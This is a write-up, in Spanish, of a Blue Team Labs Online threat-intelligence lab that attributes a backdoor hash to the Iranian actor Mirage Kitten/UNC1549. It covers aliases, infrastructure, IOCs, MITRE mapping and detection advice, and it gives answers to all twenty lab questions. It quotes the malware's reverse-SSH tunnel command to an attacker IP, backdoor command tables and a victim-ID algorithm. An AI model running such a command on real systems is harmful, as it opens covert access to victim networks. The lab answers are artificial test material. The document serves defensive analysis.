# Mirage Kitten — Blue Team Labs Online (Investigación de Threat Intelligence)

| Plataforma | Categoría | Dificultad | SO | Tags |
|---|---|---|---|---|
| Blue Team Labs Online | Threat Intelligence / Atribución APT | Easy (25 pts) | Windows | `APT` `TI` `TA` |

<img width="1910" height="719" alt="Mirage Kitten en BTLO" src="https://github.com/user-attachments/assets/900322fe-a17d-4be4-ae52-ae335faa5586" />

## 1. Escenario

Karim Adel, ingeniero de planificación de mantenimiento en **Meridian Nile Aviation Services** (contratista con sede en **El Cairo, Egipto**), no tenía nada inusual que reportar hasta que su estación de trabajo apareció en un barrido retrospectivo a inicios de noviembre de 2026. El barrido devolvió un único hash y casi nada más: el archivo ya no estaba y nadie sabía si se había ejecutado.

El caso llega al escritorio de Threat Intelligence de Nadia Fahmy con ese hash y acceso a fuentes públicas. El reto: **identificar de quién es este tooling, qué más debe cazar el equipo y qué afirmaciones publicadas se pueden defender**, sabiendo que los reportes públicos usan muchos nombres, no siempre coinciden y no siempre son independientes.

**Indicador inicial**

```
MD5: A239E655709A2518DD0B7BDBED163679
```

## 2. Metodología

El ejercicio es 100 % OSINT/CTI, sin artefactos del endpoint. El flujo fue:

1. **Pivot del hash** en VirusTotal → nombres de archivo, fechas y comentarios de la comunidad.
2. **Identificación de la familia** (NightLedger) y del actor (Mirage Kitten / UNC1549).
3. **Correlación de alias** entre vendors (Kaspersky, Group-IB, Unit 42, Microsoft, Check Point, Nextron, GTIG).
4. **Análisis del toolset relacionado** (TWOSTROKE, túnel SSH en `wtsapi32.dll`, BridgeHead, ArcBridge, MiniFast/MiniUpdate).
5. **Pivot de infraestructura** desde el C2 `aecert[.]org`.
6. **Validación crítica de las fuentes**: qué está corroborado con evidencia primaria y qué es solo una afirmación repetida.

## 3. Preguntas y respuestas

### Resumen de respuestas

| # | Pregunta (resumida) | Respuesta |
|---|---|---|
| 1 | Familia de malware y DLL legítima que imita | `NightLedger, sspicli.dll` |
| 2 | Backdoor anterior similar y fecha de su informe | `TWOSTROKE, 2025-11-17` |
| 3 | Nombres de Palo Alto Networks y Microsoft | `Screening Serpens, Smoke Sandstorm` |
| 4 | Nombre de actor vinculado pero separado y su nombre en Microsoft | `Tortoiseshell, Crimson Sandstorm` |
| 5 | SHA-256 de la muestra ligada a la IP del informe inicial | `d23c1b7b917f53e4e5a608e9870e574f7461eead277726249c4acf4a2b0bef4b` |
| 6 | Puerto remoto reenviado y puerto del ejemplo público previo | `1081, 1070` |
| 7 | ID de `list-directory` (informe posterior, informe antiguo) | `6, 7` |
| 8 | Victim ID de `FIN-WS07.meridian.lcl` | `16271e43073d60c3d0c304e3f093a093c15330e795` |
| 9 | IP y etiqueta del host del dominio del túnel | `185.253.116.81, uae8` |
| 10 | ASN dominante y número de nodos | `AS59711, 16` |
| 11 | Nodos ubicados en el país del grupo de etiquetas más grande | `2` |
| 12 | Panel de administración expuesto y puerto | `3x-ui, 2053` |
| 13 | Muestras que Group-IB relaciona con esos nodos | `0` |
| 14 | Backdoor con lógica de proxy superpuesta (Check Point, Unit 42) | `MiniFast, MiniUpdate` |
| 15 | Hashes SHA-256 únicos de Palo Alto presentes en la lista de Check Point | `12` |
| 16 | Marca de tiempo UTC antes de la cual el RAT no se ejecuta | `2026-03-27 13:30:00` |
| 17 | Puerto de instancia única si el agent ID empieza con `a3f1` | `43953` |
| 18 | Familia multiplataforma con el mismo handshake y estado HTTP de éxito | `PollCat, 404` |
| 19 | Tarea programada del stager y argumento de éxito | `BackupCheck, doit` |
| 20 | Empresa en el nombre del escenario de la ruta de compilación | `metlife` |

---

### P1 — Familia de malware y DLL que imita

> *Comience con MD5 A239E655709A2518DD0B7BDBED163679. Indique la familia del malware y el nombre de la DLL legítima que imita.*

Buscando el MD5 en VirusTotal obtenemos el SHA-256 completo y el historial del archivo. En **Names** aparece el nombre con el que se desplegó: **`sspicli.dll`**, que suplanta la librería legítima de Windows *Security Support Provider Interface*.

<img width="910" height="477" alt="VirusTotal - nombres del archivo" src="https://github.com/user-attachments/assets/1624c19c-09af-42c1-925c-74fbe9824f13" />

| Campo | Valor |
|---|---|
| MD5 | `A239E655709A2518DD0B7BDBED163679` |
| SHA-1 | `79f3ef6c6127edb0a5f43ef7a16bfb3418860e19` |
| SHA-256 | `24771d0a69e442b9493ab1406e0253be1acd31d83f593177fd736f7f6d629ed9` |
| Tamaño | 1,110,528 bytes |
| First Seen In The Wild | 2026-06-15 12:13:36 UTC |
| Nombres observados | `sspicli.dll`, `aasg9117x.exe`, `a239e655…dd5dc17b-….dll` |

En los comentarios de VirusTotal, un analista independiente identifica la muestra como el **backdoor NightLedger**, atribuido a **Mirage Kitten / UNC1549**:

<img width="879" height="798" alt="Comentario de la comunidad en VirusTotal" src="https://github.com/user-attachments/assets/6d7a89ad-0241-43a3-964b-16f3df382c43" />

Datos clave de ese análisis estático:

- **Build real:** 2026-06-15 00:35:54 UTC. El timestamp del PE está en cero y el Rich header fue eliminado (*timestomping*), pero sobrevivió el directorio de depuración **POGO**.
- **Strings cifradas:** LCG por string con constantes PCG64 + transformación `*0x9B`.
- **Agent ID** cacheado en el archivo `\center`, codificado en **ROT18** (máx. 255 bytes).
- **Job BITS** `vsBitsDownloadJob` + `vsBitsDownloadJob.json`.
- **Segunda etapa** cargada con `GetProcAddress(hMod, "DllStart")` (comando 43).
- **User-Agent** `Chrome/147.0.0.0` sin token `Edg`; timeout de conexión WinHTTP de 600 s.
- El delimitador `(#%%#)` aparece **literal** en las respuestas del C2, lo que sirve para firmas de red.

**Cadena de ejecución (Kaspersky):** el atacante coloca `SspiCli.dll` junto al binario firmado **`AppVShNotify.exe`**. Este importa `RPCRT4.dll`, que hace *delay-load* de `SspiCli.dll` al hacer una llamada RPC autenticada. La DLL maliciosa reenvía las exportaciones a la librería real, crea el mutex `A8215357-F99A-44FE-BC65-D8F0434B0C03` y hace beacon por HTTPS a `realhealthshop[.]com/edfcvfgbhnjmkqwasderfgg` (fallback `tjconsultingservices[.]com`).

| ID | Función | ID | Función |
|---|---|---|---|
| 1 | Identidad de usuario/host | 43 | Cargar DLL (2.ª etapa) |
| 3 | Ejecutar proceso | 56 | Matar proceso |
| 17 | Listar directorios | 62 | Borrar archivo |
| 20 | Descargar archivo | 69 | Terminar hilo |
| 25 | Info de host/red | 70 | Subir archivo al C2 |
| 27 | Copiar archivo | 75 | Enumerar unidades |
| 30 | Cambiar intervalo de beacon | 90 | Listar procesos |
| 36 | Captura de pantalla | 93 | Robar `C:\Windows\debug\NetSetup.log` |

✅ **Respuesta:** `nightledger, sspicli.dll`

### P2 — Backdoor anterior con un C2 parecido

> *Su análisis C2 se asemeja a una puerta trasera anterior del mismo actor. Proporcione esa puerta trasera y la fecha de publicación del informe que cita la descripción inicial.*

Kaspersky compara el parseo de tareas de NightLedger (delimitador `#%%#`) con **TWOSTROKE**, que usa codificación hex y el separador `@##@`. TWOSTROKE lo documentó Google Threat Intelligence (GTIG) en su informe sobre UNC1549 del **17 de noviembre de 2025**.

<img width="1240" height="855" alt="Group-IB - perfil de TWOSTROKE" src="https://github.com/user-attachments/assets/a25f02ec-425b-442b-8a85-389e43596d31" />

TWOSTROKE es un backdoor C++ con uso intensivo de STL, similitudes de código con **MINIBIKE** y una lista de C2 *hardcodeada* que rota automáticamente por HTTPS/443.

✅ **Respuesta:** `TWOSTROKE, 2025-11-17`

### P3 — Nombres en Palo Alto Networks y Microsoft

> *Indique los nombres que Palo Alto Networks y Microsoft utilizan para este clúster.*

Unit 42 rastrea al grupo como **Screening Serpens** (alias UNC1549, Smoke Sandstorm, Iranian Dream Job). Microsoft lo llama **Smoke Sandstorm** (antes BOHRIUM / DEV-0056).

<img width="1891" height="915" alt="Unit 42 - Screening Serpens" src="https://github.com/user-attachments/assets/856e9647-8528-4867-9393-ddb704e71b57" />

✅ **Respuesta:** `Screening Serpens, Smoke Sandstorm`

### P4 — Nombre de un grupo vinculado pero separado

> *Una publicación posterior utiliza un nombre de actor diferente que otras fuentes tratan como un grupo vinculado pero separado. Indique ese nombre y el nombre que Microsoft le da.*

Group-IB publicó su análisis con el nombre **Tortoiseshell** y lo trata como si fuera Mirage Kitten / UNC1549 / Nimbus Manticore. Sin embargo, otras fuentes consideran a Tortoiseshell un grupo **relacionado pero distinto** (Imperial Kitten), que Microsoft rastrea como **Crimson Sandstorm**. Es un buen ejemplo del aviso del escenario: los nombres no siempre coinciden.

<img width="1118" height="763" alt="Group-IB - perfil de Tortoiseshell" src="https://github.com/user-attachments/assets/bb1e2597-623f-427f-8b3e-176186200eee" />

✅ **Respuesta:** `Tortoiseshell, Crimson Sandstorm`

### P5 — Muestra vinculada a la única IP del informe inicial

> *El informe inicial publica una única dirección IP. Investigaciones posteriores vincularon una muestra de Windows a dicha dirección. Proporcione el hash SHA-256 de esa muestra.*

La única IP del informe de Kaspersky es `172[.]86[.]98[.]113`. Group-IB, pivotando desde ella, encontró una DLL que se hace pasar por `wtsapi32.dll` (Windows Terminal Server SDK):

<img width="1124" height="947" alt="Group-IB - SSH Tunneling Tool" src="https://github.com/user-attachments/assets/c235d687-8876-4ac0-a120-5c9e5826ca80" />

| Campo | Valor |
|---|---|
| MD5 | `07dd28b748656e9e1a870c538d6df68c` |
| SHA-1 | `e39bb97415978fa3484298735bd020662a51f3ab` |
| SHA-256 | `d23c1b7b917f53e4e5a608e9870e574f7461eead277726249c4acf4a2b0bef4b` |
| Link time | 19-08-2021 20:29:23 UTC |
| Tipo | PE32+ DLL x86-64, MSVC 19.29.30140 |

✅ **Respuesta:** `d23c1b7b917f53e4e5a608e9870e574f7461eead277726249c4acf4a2b0bef4b`

### P6 — Puerto remoto reenviado

> *Esa muestra se conecta a través de un puerto remoto reenviado. Indique ese puerto y, a continuación, el puerto del ejemplo público anterior de la misma técnica.*

La muestra abusa del **cliente OpenSSH nativo de Windows** para crear un túnel inverso (`-R`). Todo lo que llegue a `localhost:1081` en el servidor del atacante entra a la red de la víctima sin abrir puertos de entrada:

```
C:\windows\system32\openssh\ssh.exe root@172[.]86[.]98[.]113 -p 443 -i C:\Windows\System32\config\systemprofile\ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -R 1081
```

<img width="1097" height="773" alt="Línea de comandos SSH y pseudocódigo" src="https://github.com/user-attachments/assets/693055ac-e654-4d6e-b88d-3070be5c400c" />

En el pseudocódigo se ve la línea de comandos armada por fragmentos y ejecutada con `CreateProcessA`, resuelto dinámicamente con `LoadLibraryA("kernel32.dll")` + `GetProcAddress`. El ejemplo público anterior de la misma técnica usaba el puerto **1070**.

✅ **Respuesta:** `1081, 1070`

### P7 — Numeración del comando `list-directory`

> *El informe sobre la puerta trasera antigua y un informe posterior sobre una muestra similar numeran sus comandos de forma diferente. Indique el ID del comando `list-directory` en el informe posterior y luego en el antiguo.*

Group-IB encontró una segunda `wtsapi32.dll` muy parecida a TWOSTROKE (SHA-256 `597c40e0b23f38f30a3c85be0510b14985b2948895819c899e3f3c8f200aa437`, C2 `neexportfolio[.]com` y sus hostnames de Azure). Su tabla de comandos numera del 0 al 7:

| ID | Función |
|---|---|
| 0 | Subir/exfiltrar archivo al C2 |
| 1 | Ejecutar archivo o comando |
| 2 | Ejecutar DLL en memoria |
| 3 | Descargar archivo del C2 |
| 4 | Obtener usuario |
| 5 | Obtener nombre de equipo |
| **6** | **Listar directorio** |
| 7 | Borrar archivo |

En el informe antiguo de GTIG sobre TWOSTROKE, el mismo comando tiene el ID **7**.

✅ **Respuesta:** `6, 7`

### P8 — Cálculo del Victim ID

> *El nombre completo del host es FIN-WS07.meridian.lcl. Trátelo como ASCII y calcule el identificador de la víctima utilizando la descripción de la muestra similar que aparece en el informe posterior.*

Según Group-IB, la variante TWOSTROKE:

1. Obtiene el FQDN con `GetComputerNameExW`.
2. Hace XOR con la clave `"Pn"`.
3. Codifica el resultado en hex.
4. Invierte los últimos dos tercios del string hex.

<img width="1460" height="42" alt="Cálculo del victim ID" src="https://github.com/user-attachments/assets/56662286-5df4-4a22-8f09-6ae38ead4493" />

```python
s = b'FIN-WS07.meridian.lcl'; k = b'Pn'
h = bytes(c ^ k[i % 2] for i, c in enumerate(s)).hex()
t = len(h) // 3
print(h[:t] + h[t:][::-1])
# 16271e43073d60c3d0c304e3f093a093c15330e795
```

✅ **Respuesta:** `16271e43073d60c3d0c304e3f093a093c15330e795`

### P9 — Host publicado del dominio del túnel

> *Siga el dominio incrustado en la configuración del túnel hasta su host publicado. Indique la dirección IP y la etiqueta de infraestructura de ese host.*

El dominio incrustado en la configuración de **ArcBridge** es `aecert[.]org` (puerto 443, ID `4B8CC395-A26F-41F1-A1DC-8B993D9D41D2`). En el grafo de Group-IB, `aecert[.]org` resuelve a **`185.253.116[.]81`**, que en el DNS pasivo aparece como `uae8.locat[.]sbs` y `uae8.tiktok-u[.]sbs`.

<img width="1211" height="662" alt="Group-IB Graph - pivot desde aecert.org" src="https://github.com/user-attachments/assets/338b8ee2-c62f-4e54-8ddb-090cf576678e" />

| Dominio | Registrar | Registro | Estado |
|---|---|---|---|
| `locat[.]sbs` | Global Domain Group LLC | 2026-05-18 | Activo, NS Cloudflare |
| `tiktok-u[.]sbs` | Global Domain Group LLC | 2026-02-26 | Suspendido (client hold) |

✅ **Respuesta:** `185.253.116.81, uae8`

### P10 — ASN dominante

> *Un sistema autónomo domina ese mapa de infraestructura. Indique su ASN y cuántos nodos aloja.*

En la tabla de Group-IB, **AS59711 (HZ)** aloja `uae1–uae3`, `uae5–uae14` (13 nodos) y `sau1–sau3` (3 nodos), en total **16**. El resto se reparte entre Melbicom, HZ-UK, HZ-CA, Beltelecom, Vultr, TimeWeb, Cloud.ru y WAIcore.

<img width="1027" height="503" alt="Tabla de subdominios - ASN" src="https://github.com/user-attachments/assets/98bcaa29-dcdc-4ea5-831b-c41e4d7ff081" />

✅ **Respuesta:** `AS59711, 16`

### P11 — Nodos en el país del grupo de etiquetas más grande

> *El grupo de etiquetas más grande sugiere un país. ¿Cuántos de sus nodos ubica la misma tabla en ese país?*

El grupo más grande es `uae*` (14 nodos), que sugiere **Emiratos Árabes Unidos**. Pero la tabla ubica físicamente en UAE solo **2**: `uae1` (`89.44.80[.]168`) y `uae4` (`95.174.68[.]199`). Los demás están en Arabia Saudita, Rumanía, Francia o sin país asignado. Esto confirma que **la etiqueta de un servidor no prueba la ubicación ni la víctima**.

✅ **Respuesta:** `2`

### P12 — Panel de administración expuesto

> *Un nodo expone un panel de administración con nombre. Indique el nombre del panel y el puerto.*

`uae5` (`89.44.80[.]6`, Rumanía) expone, además del patrón común (80/Caddy, 443, 2222/TLS), un panel **3x-ui** en el puerto **2053**. 3x-ui se usa para administrar proxies Xray/V2Ray.

<img width="1080" height="479" alt="Servicios expuestos - uae5 con 3x-ui" src="https://github.com/user-attachments/assets/c36bd96b-adce-4e8c-9604-caaf16096be9" />

✅ **Respuesta:** `3x-ui, 2053`

### P13 — Muestras relacionadas con los nodos

> *¿Cuántas muestras de malware identifica el equipo que publicó este mapa como relacionadas con estos nodos?*

Group-IB lo dice de forma explícita: el uso de esta infraestructura **no está claro** porque **no se identificó ninguna muestra relacionada**. Lo único que observa es que los servidores siguieron siendo los mismos después de que el registrar suspendiera `tiktok-u[.]sbs`, y que los subdominios se movieron a `locat[.]sbs`.

<img width="1146" height="246" alt="Group-IB - sin muestras relacionadas" src="https://github.com/user-attachments/assets/799a6ecb-0030-476d-bfb9-8d5e3c47804c" />

✅ **Respuesta:** `0`

### P14 — Backdoor con dos nombres públicos

> *El informe de semillas indica que la lógica de proxy de un túnel se superpone con una puerta trasera conocida con dos nombres públicos. Proporcione ambos nombres, comenzando por el de Check Point.*

Kaspersky relaciona la lógica de proxy de su backdoor interno (*Retrograde*) con la familia que **Check Point** llama **MiniFast** y **Unit 42** llama **MiniUpdate**.

✅ **Respuesta:** `MiniFast, MiniUpdate`

### P15 — Hashes compartidos entre Palo Alto y Check Point

> *Compare las listas de IOC SHA-256 publicadas por ambos proveedores, sin distinguir mayúsculas y minúsculas y eliminando duplicados. ¿Cuántos hashes únicos de Palo Alto aparecen también en la lista de Check Point?*

Normalizando ambas listas a minúsculas y quitando duplicados, la intersección es de **12** hashes. Esto refuerza el aviso del escenario: cuando dos vendors "coinciden", muchas veces están reportando **las mismas muestras**, así que no son fuentes independientes.

✅ **Respuesta:** `12`

### P16 — RAT con bloqueo por fecha

> *Un RAT en esa actividad se niega a ejecutarse antes de un momento predefinido. Indique la marca de tiempo en UTC.*

Unit 42 reporta que al menos una variante se compiló y desplegó con instrucciones de tiempo específicas (T1480, *execution guardrails*). Antes de **2026-03-27 13:30:00 UTC** el RAT no se ejecuta, lo que coincide con la segunda ola de la campaña de finales de marzo de 2026.

✅ **Respuesta:** `2026-03-27 13:30:00`

### P17 — Puerto de instancia única derivado del agent ID

> *Una familia multiplataforma posterior incluye una compilación cuyo puerto de instancia única se deriva del ID del agente. Si el ID comienza con a3f1, ¿a qué puerto se enlaza?*

En lugar de un mutex, esa compilación hace *bind* a un puerto local calculado a partir del agent ID para garantizar una sola instancia. Con un ID que empieza por `a3f1`, el puerto resultante es **43953**.

✅ **Respuesta:** `43953`

### P18 — Handshake inusual compartido

> *Otra familia multiplataforma comparte un comportamiento de establecimiento de conexión inusual con la puerta trasera nativa de Q14. Indica la familia y el estado HTTP que se considerarán como éxito.*

La familia **PollCat** comparte con MiniFast/MiniUpdate un handshake atípico: interpreta un **HTTP 404** como conexión exitosa. Para un defensor, eso significa que no se debe descartar tráfico de C2 solo porque las respuestas sean 404.

✅ **Respuesta:** `PollCat, 404`

### P19 — Persistencia del stager

> *Un hash de Check Point pertenece a un stager que posteriormente es examinado por los responsables de respuesta a incidentes. Indique la tarea programada que crea y el argumento que indica que la tarea se completa correctamente.*

Nextron analizó en un incidente real el stager .NET cargado con **AppDomain hijacking**: un `setup.exe.config` alterado de un componente legítimo de Visual Studio carga `TOTPGuard.dll`. El stager persiste con la tarea programada **`BackupCheck`** y usa el argumento **`doit`** (cadena `$b1 = "doit"` en la regla YARA).

✅ **Respuesta:** `BackupCheck, doit`

### P20 — Nombre de empresa en la ruta de compilación

> *Una regla de detección derivada de ese incidente revela el nombre de un escenario de ruta de compilación. ¿Qué nombre de empresa aparece en él?*

La regla YARA de Nextron `MAL_APT_Nimbus_Manticore_Stager_May26` incluye el string de la ruta PDB:

<img width="1910" height="987" alt="Nextron - regla YARA del stager" src="https://github.com/user-attachments/assets/a502b07e-458f-4f25-bbfd-a8a75d529103" />

```
$a3 = "\\AppDomainInjection-metlifeScenario\\TOTP" ascii
```

El escenario se llama `metlifeScenario`. Que aparezca **MetLife** sugiere que el operador preparó el señuelo imitando a esa empresa.

✅ **Respuesta:** `metlife`

## 4. Perfil del actor de amenaza

| Atributo | Detalle |
|---|---|
| **Nombre (Kaspersky)** | Mirage Kitten |
| **Alias** | UNC1549 (Mandiant/GTIG), Nimbus Manticore (Check Point), Smoke Sandstorm, antes BOHRIUM / DEV-0056 (Microsoft), Screening Serpens (Unit 42), Iranian Dream Job |
| **Grupo vinculado pero separado** | Tortoiseshell / Imperial Kitten (Microsoft: **Crimson Sandstorm**). Group-IB lo usa como sinónimo, pero otras fuentes lo tratan como otro clúster |
| **Origen / patrocinio** | 🇮🇷 **Irán**. Group-IB lo vincula al **IRGC** (Cuerpo de la Guardia Revolucionaria Islámica); Unit 42 lo alinea con objetivos de inteligencia iraníes |
| **Activo desde** | Al menos julio de 2018 |
| **Motivación** | Ciberespionaje y recolección de inteligencia |
| **Sectores objetivo** | Aeroespacial y aviación, defensa, telecomunicaciones, proveedores de TI, gobierno, servicios financieros |
| **Acceso inicial** | Spear-phishing con falsas ofertas de empleo (*Dream Job*), portales de reclutamiento falsos, páginas de videoconferencia clonadas, watering hole, cadena de suministro |
| **Rasgo distintivo** | DLL side-loading con binarios firmados, abuso de Azure y Cloudflare para C2, rotación rápida de dominios (muchos con dueños legítimos previos) |

### 4.1 Países relacionados

**País de origen:** Irán.

**Países objetivo o con víctimas reportadas:**

| Región | Países | Fuente |
|---|---|---|
| Medio Oriente | 🇮🇱 Israel, 🇦🇪 Emiratos Árabes Unidos, 🇸🇦 Arabia Saudita, 🇯🇴 Jordania, 🇹🇷 Turquía, 🇧🇭 Baréin, estados del CCG | Unit 42, Kaspersky, Group-IB, Microsoft |
| África | 🇪🇬 **Egipto** (caso de este lab), 🇹🇿 Tanzania, 🇪🇹 Etiopía, 🇧🇫 Burkina Faso | Kaspersky |
| Asia | 🇵🇰 Pakistán (organización aeroespacial) | Kaspersky |
| Europa | 🇬🇧 Reino Unido, 🇫🇷 Francia, 🇧🇾 Bielorrusia, 🇩🇰 Dinamarca, 🇸🇪 Suecia, 🇵🇹 Portugal, 🇦🇱 Albania | Group-IB, Check Point |
| América / Oceanía | 🇺🇸 Estados Unidos, 🇨🇦 Canadá, 🇦🇺 Australia | Unit 42, Group-IB |

**Países donde se aloja la infraestructura** (no son necesariamente víctimas): Rumanía, Francia, Polonia, Arabia Saudita, EAU, Reino Unido, Bielorrusia, Canadá, Australia, Japón, Seychelles, Rusia y Alemania.

> ⚠️ Los nombres de subdominios con códigos de país (`uae`, `sau`, `uk`, `bel`, `can`, `au`, `jp`) **sugieren**, pero no prueban, a quién se dirigen. Group-IB lo dice explícitamente.

## 5. Arsenal / familias de malware del actor

| Familia | Tipo | Notas |
|---|---|---|
| **NightLedger** | Backdoor (C++) | **Muestra de este lab.** `sspicli.dll` + `AppVShNotify.exe`, HTTPS, delimitador `#%%#` |
| **TWOSTROKE** | Backdoor (C++) | Primera etapa, rotación de C2, separador `@##@`, victim ID XOR "Pn" |
| **MINIBIKE** | Backdoor | Comparte código con TWOSTROKE |
| **MINIBUS / MINIJUNK** | Backdoors | Evolución de MINIBIKE; MiniJunk documentado por Check Point |
| **MiniBrowse** | Stealer | Robo de credenciales de navegador (Check Point) |
| **MiniFast / MiniUpdate** | Backdoor/RAT | MiniFast (Check Point) = MiniUpdate (Unit 42); Kaspersky: *Retrograde*. Un RAT con *time gate* 2026-03-27 13:30 UTC |
| **PollCat** | Familia multiplataforma | Mismo handshake atípico que MiniFast: HTTP 404 = éxito |
| **BridgeHead** | Túnel SOCKS5 sobre WebSocket | `unbcl.dll` / `libwinpthread-1.dll`; *gate* por nombre de usuario |
| **ArcBridge** | Túnel WebSocket | C2 `aecert[.]org`; comandos `OPEN:` y `DNS:` |
| **LIGHTRAIL / POLLBLEND** | Tunelizadores | Reporte previo de GTIG |
| **Túnel SSH (`wtsapi32.dll`)** | Túnel SSH inverso | Abusa de OpenSSH nativo, `-R 1081` → `172.86.98.113:443` |
| **TOTPGuard.dll** | Stager .NET | AppDomain hijacking, tarea programada `BackupCheck` (Nextron) |

## 6. Mapeo MITRE ATT&CK

| Táctica | Técnica | Evidencia |
|---|---|---|
| Initial Access | T1566 Phishing | Lures de reclutamiento falsos |
| Execution | T1059.003 Windows Command Shell | TWOSTROKE |
| Persistence / Defense Evasion | T1574.001 DLL Search Order Hijacking | `sspicli.dll`, `wtsapi32.dll` |
| Persistence | T1053.005 Scheduled Task | `BackupCheck` |
| Defense Evasion | T1574.014 AppDomainManager | `setup.exe.config` → `TOTPGuard.dll` |
| Defense Evasion | T1036 Masquerading | DLLs con nombres de librerías de Windows |
| Defense Evasion | T1027.007 Dynamic API Resolution / T1027.013 Encrypted/Encoded File | Strings cifradas, `GetProcAddress` |
| Defense Evasion | T1070.006 Timestomp | PE timestamp en cero, Rich header eliminado |
| Defense Evasion | T1480 Execution Guardrails | BridgeHead verifica el usuario; RAT con *time gate* |
| Defense Evasion | T1197 BITS Jobs | `vsBitsDownloadJob` |
| Discovery | T1082, T1033, T1057, T1083, T1120 | Comandos de reconocimiento de host |
| Collection | T1113 Screen Capture | Comando 36 |
| Command and Control | T1071.001 Web Protocols / T1573 Encrypted Channel | HTTPS y WSS sobre 443 |
| Command and Control | T1572 Protocol Tunneling / T1090 Proxy | Túnel SSH, BridgeHead, ArcBridge |
| Command and Control | T1105 Ingress Tool Transfer | Comandos 20 y 43 |
| Exfiltration | T1041 Exfiltration Over C2 Channel | Comando 70 |
| Impact (limpieza) | T1070.004 File Deletion | Comando 62 |

## 7. Indicadores de Compromiso (IOCs)

> Todos los indicadores están *defanged*. Varios dominios tuvieron **dueños legítimos antes y después** del actor: limita cualquier retro-hunt a la ventana de uso del atacante.

**Hashes**

```
# NightLedger (sspicli.dll)
MD5     A239E655709A2518DD0B7BDBED163679
SHA256  24771d0a69e442b9493ab1406e0253be1acd31d83f593177fd736f7f6d629ed9

# Túnel SSH (wtsapi32.dll)
SHA256  d23c1b7b917f53e4e5a608e9870e574f7461eead277726249c4acf4a2b0bef4b

# TWOSTROKE-like (wtsapi32.dll)
SHA256  597c40e0b23f38f30a3c85be0510b14985b2948895819c899e3f3c8f200aa437

# BridgeHead (MD5)
6038D42AF0AFFD1FB263F470C0956F6B  AE628EFA305387B633DCE82F9364875B
F7D36CC5904A53252D2BB3D21615134F  C90F0EFADBF322E5EB1C4103A38C30E6
D09B14A2FE01C7363ECC56F5D046162C  C832ECD135781B11F59E3FFFB3D2B6AC

# ArcBridge (MD5)
5FA15EF96808EA82F0A6176F0BB4B386  42F847597109DA2A220391BB09D00676
AFB1C1583606599C7272CFB33CC6F498
```

**Red**

```
realhealthshop[.]com        tjconsultingservices[.]com   businessmixture[.]com
aecert[.]org                neexportfolio[.]com          global-reds[.]com
maadinglobal[.]com          business-deegital[.]com      thehealth-life[.]com
healthcarezoomcenteral[.]org                             buisness-centeral-transportation[.]com
smartconnect[.]azurewebsites[.]net                       neexportfolio[.]azurewebsites[.]net
locat[.]sbs                 tiktok-u[.]sbs
172[.]86[.]98[.]113         185[.]253[.]116[.]81         89[.]44[.]80[.]6
```

**Host**

```
Mutex NightLedger : A8215357-F99A-44FE-BC65-D8F0434B0C03
Mutex ArcBridge   : F56E68DA-4A89-46B4-9AC8-7290A7651000
Side-load         : AppVShNotify.exe + sspicli.dll (fuera de System32)
BITS job          : vsBitsDownloadJob / vsBitsDownloadJob.json
Cache agent ID    : <dir del proceso host>\center  (ROT18)
URIs NightLedger  : /edfcvfgbhnjmkqwasderfgg  /wsdefvvbnhyuijkplmbgfrtt  /qasxcdfvgbhnmyuioplkhnj
User-Agent        : ...Chrome/147.0.0.0 Safari/537.36   (sin token Edg)
SSH               : ssh.exe ... -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -R 1081
```

## 8. Evaluación crítica de las fuentes

El escenario advierte que los reportes "no siempre coinciden ni son independientes". Observaciones:

- **Kaspersky es la fuente primaria** de NightLedger, BridgeHead y ArcBridge. Group-IB arrancó su investigación **a partir** del reporte de Kaspersky, así que coinciden en indicadores pero **no son independientes**.
- **Group-IB usa "Tortoiseshell" como sinónimo**, pero otras fuentes lo tratan como un grupo distinto (Crimson Sandstorm). Hay que citar con cuidado cuál nombre usa cada vendor.
- **Palo Alto y Check Point comparten 12 hashes SHA-256**, así que su "coincidencia" no es evidencia independiente.
- **Kaspersky no atribuye a un Estado.** La atribución a Irán/IRGC viene de Group-IB, Unit 42, Check Point y Microsoft, no del reporte original.
- El análisis comunitario (`yankywilson/mirage-kitten-toolkit`) **corrobora con evidencia primaria** varias afirmaciones de Kaspersky (URIs, mutex, side-load) y aporta datos nuevos (build date, UA, BITS job). Al ser de un solo analista, conviene tratarlo como fuente de confianza media.
- La lista de países objetivo del FAQ de Group-IB (p. ej. Albania) **no está respaldada** por su propia tabla de infraestructura.
- Siete de los once dominios C2 tuvieron dueños legítimos: **hay que limitar por fechas** cualquier búsqueda retroactiva para no generar falsos positivos.

## 9. Recomendaciones para el SOC

1. **Cazar el hash y sus hermanos** (sección 7) en EDR (Defender for Endpoint / Sophos) y en el SIEM (Wazuh), incluyendo telemetría histórica.
2. **Detectar side-loading:** alertar cuando `sspicli.dll`, `wtsapi32.dll`, `unbcl.dll` o `libwinpthread-1.dll` se carguen desde rutas fuera de `System32`/`SysWOW64`, y cuando `AppVShNotify.exe` se ejecute desde ubicaciones no estándar.
3. **Vigilar OpenSSH nativo:** cualquier `ssh.exe` con `-R`, `StrictHostKeyChecking=no` o `UserKnownHostsFile=/dev/null` debería generar una alerta de alta severidad. Si OpenSSH Client no es necesario, deshabilitarlo.
4. **Revisar jobs BITS** (`Get-BitsTransfer -AllUsers`) y el evento 59/60 de `Microsoft-Windows-Bits-Client` buscando `vsBitsDownloadJob`.
5. **Firmas de red:** buscar el delimitador `#%%#` en respuestas HTTP, las URIs de NightLedger, WebSocket upgrades hacia dominios `*.azurewebsites.net` poco comunes y conexiones salientes a 443 que no son TLS.
6. **Bloquear IOCs de red** en el firewall perimetral (FortiGate) y en el proxy/DNS, aplicando las ventanas de tiempo.
7. **Aplicar YARA/Sigma/KQL** públicos (Nextron, repositorio de yankywilson) y vigilar AppDomain hijacking en archivos `*.exe.config` de aplicaciones .NET.
8. **Concientización:** el vector inicial son ofertas de trabajo falsas en LinkedIn y portales de reclutamiento. Ingeniería, aviación y defensa son los perfiles más atacados.

## 10. Conclusión

El hash encontrado en la estación de Karim Adel corresponde a **NightLedger**, un backdoor desplegado como `sspicli.dll` mediante side-loading de `AppVShNotify.exe`, y atribuido a **Mirage Kitten (UNC1549 / Nimbus Manticore / Smoke Sandstorm / Screening Serpens)**, un APT con nexo iraní ligado al IRGC que hace espionaje contra los sectores aeroespacial, de aviación y de defensa. Para un contratista de aviación en Egipto, el perfil encaja con la victimología publicada.

